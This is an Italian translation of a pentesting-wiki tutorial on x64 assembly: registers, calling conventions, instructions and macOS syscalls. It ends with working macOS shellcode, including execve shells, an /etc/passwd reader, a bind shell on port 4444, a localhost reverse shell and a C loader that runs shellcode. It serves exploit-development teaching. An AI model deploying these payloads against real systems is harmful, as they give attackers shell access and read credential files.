# <span class="translation-source-anchor" id="introduction-to-x64"></span>Introduzione a x64

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**Introduzione a x64**

x64, noto anche come x86-64 o AMD64, è l’estensione a 64 bit dell’architettura del set di istruzioni x86. È ancora molto diffuso nell’informatica desktop e server ed è l’architettura usata dai Mac basati su Intel; i Mac con Apple silicon usano invece arm64. I manuali dell’architettura Intel definiscono i registri, il set di istruzioni e le modalità operative riepilogati di seguito. <sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="registers"></span>**Registri**

x64 amplia l’architettura x86 e dispone di **16 registri generici** denominati `rax`, `rbx`, `rcx`, `rdx`, `rbp`, `rsp`, `rsi`, `rdi` e da `r8` a `r15`. Ognuno di questi può contenere un valore a **64 bit** (8 byte). Questi registri dispongono anche di sottoregistri a 32, 16 e 8 bit, per garantire la compatibilità e svolgere compiti specifici.

1. **`rax`** - Tradizionalmente usato per i **valori restituiti** dalle funzioni.
2. **`rbx`** - Spesso usato come **registro base** per le operazioni di memoria.
3. **`rcx`** - Usato comunemente per i **contatori di ciclo**.
4. **`rdx`** - Usato in vari ruoli, comprese le operazioni aritmetiche estese.
5. **`rbp`** - **Puntatore base** del frame dello stack.
6. **`rsp`** - **Puntatore dello stack**, tiene traccia della cima dello stack.
7. **`rsi`** e **`rdi`** - Usati come indici **sorgente** e **destinazione** nelle operazioni su stringhe e memoria.
8. Da **`r8`** a **`r15`** - Registri generici aggiuntivi introdotti con x64.

### <span class="translation-source-anchor" id="calling-convention"></span>**Convenzione di chiamata**

La convenzione di chiamata x64 varia a seconda del sistema operativo. Per esempio:

- **Windows**: i primi **quattro parametri** vengono passati nei registri **`rcx`**, **`rdx`**, **`r8`** e **`r9`**. I parametri successivi vengono inseriti nello stack. Il valore restituito si trova in **`rax`**.
- **System V (comunemente usato nei sistemi simili a UNIX)**: i primi **sei parametri interi o puntatori** vengono passati nei registri **`rdi`**, **`rsi`**, **`rdx`**, **`rcx`**, **`r8`**, e **`r9`**. Anche il valore restituito si trova in **`rax`**.

Se la funzione ha più di sei parametri, i **rimanenti vengono passati nello stack**. **RSP**, il puntatore dello stack, deve essere **allineato a 16 byte**: ciò significa che, prima di ogni chiamata, l’indirizzo a cui punta deve essere divisibile per 16. Ciò significa che normalmente dovremmo assicurarci che RSP sia correttamente allineato nel nostro shellcode prima di effettuare una chiamata a funzione. Tuttavia, in pratica, le chiamate di sistema funzionano spesso anche se questo requisito non è soddisfatto.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Convenzione di chiamata in Swift

Swift ha una propria **convenzione di chiamata** che si può trovare in [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64)

### <span class="translation-source-anchor" id="common-instructions"></span>**Istruzioni comuni**

Le istruzioni x64 offrono un ricco insieme, mantenendo la compatibilità con le precedenti istruzioni x86 e introducendone di nuove.

- **`mov`**: **Sposta** un valore da un **registro** o una **posizione di memoria** a un altro.
  - Esempio: `mov rax, rbx` — Sposta il valore da `rbx` a `rax`.
- **`push`** e **`pop`**: Inseriscono o rimuovono valori dallo **stack**.
  - Esempio: `push rax` — Inserisce nello stack il valore contenuto in `rax`.
  - Esempio: `pop rax` — Estrae il valore in cima allo stack e lo inserisce in `rax`.
- **`add`** e **`sub`**: operazioni di **addizione** e **sottrazione** .
  - Esempio: `add rax, rcx` — Somma i valori contenuti in `rax` e `rcx`, memorizzando il risultato in `rax`.
- **`mul`** e **`div`**: operazioni di **moltiplicazione** e **divisione** . Nota: queste istruzioni hanno comportamenti specifici per quanto riguarda l'uso degli operandi.
- **`call`** e **`ret`**: si usano per **chiamare** le funzioni e **ritornarvi**.
- **`int`**: si usa per generare un **interrupt** software. Per esempio, `int 0x80` veniva usata per le chiamate di sistema in Linux x86 a 32 bit.
- **`cmp`**: **Confronta** due valori e imposta i flag della CPU in base al risultato.
  - Esempio: `cmp rax, rdx` — Confronta `rax` con `rdx`.
- **`je`, `jne`, `jl`, `jge`, ...**: istruzioni di **salto condizionale** che modificano il flusso di controllo in base ai risultati di un precedente `cmp` o test.
  - Esempio: dopo un'istruzione `cmp rax, rdx`, `je label` — Salta a `label` se `rax` è uguale a `rdx`.
- **`syscall`**: si usa per le **chiamate di sistema** in alcuni sistemi x64 (come i moderni sistemi Unix).
- **`sysenter`**: un'istruzione ottimizzata per le **chiamate di sistema** su alcune piattaforme.

### <span class="translation-source-anchor" id="function-prologue"></span>**Prologo di funzione**

1. **Salva il vecchio puntatore base**: `push rbp` (salva il puntatore base del chiamante)
2. **Sposta il puntatore dello stack corrente nel puntatore base**: `mov rbp, rsp` (imposta il nuovo puntatore base per la funzione corrente)
3. **Alloca spazio sullo stack per le variabili locali**: `sub rsp, <size>` (dove `<size>` è il numero di byte necessari)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Epilogo della funzione**

1. **Sposta il puntatore base corrente nel puntatore dello stack**: `mov rsp, rbp` (dealloca le variabili locali)
2. **Estrai il vecchio puntatore base dallo stack**: `pop rbp` (ripristina il puntatore base del chiamante)
3. **Ritorna**: `ret` (restituisce il controllo al chiamante)

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>chiamate di sistema

Esistono diverse classi di chiamate di sistema; [**puoi trovarle qui**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h)**:**

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

Poi puoi trovare il numero di ogni chiamata di sistema [**a questo URL**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master)**:**

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

Quindi, per chiamare la chiamata di sistema `open` (**5**) della classe **Unix/BSD** , devi aggiungere: `0x2000000`

Quindi, il numero della chiamata di sistema per invocare open sarebbe `0x2000005`

### <span class="translation-source-anchor" id="shellcodes"></span>Shellcode

Per compilare:

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

Per estrarre i byte:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>Codice C per testare lo shellcode</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### Shell

I seguenti esempi minimi invocano `execve` usando la convenzione delle chiamate di sistema x86-64 di macOS:

Per l'implementazione ARM64 corrispondente e il codice sorgente originale dello shellcode, consulta la [pagina dell'assembly di base ARM64](arm64-basic-assembly.md#shell).

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Leggere con cat

L'obiettivo è eseguire `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`, quindi il secondo argomento (x1) è un array di parametri (che in memoria corrisponde a uno stack di indirizzi).

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>Invocare un comando con sh

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### <span class="translation-source-anchor" id="bind-shell"></span>Shell bind

Shell bind da [https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html) sulla **porta 4444**<sup>[[2]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell inversa

Shell inversa da [https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html). Shell inversa verso **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Intel - Manuali per sviluppatori software delle architetture Intel 64 e IA-32](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm - Shellcode Bind Shell macOS TCP 4444 (senza null)](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm - Shellcode Reverse Shell macOS 127.0.0.1:4444](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
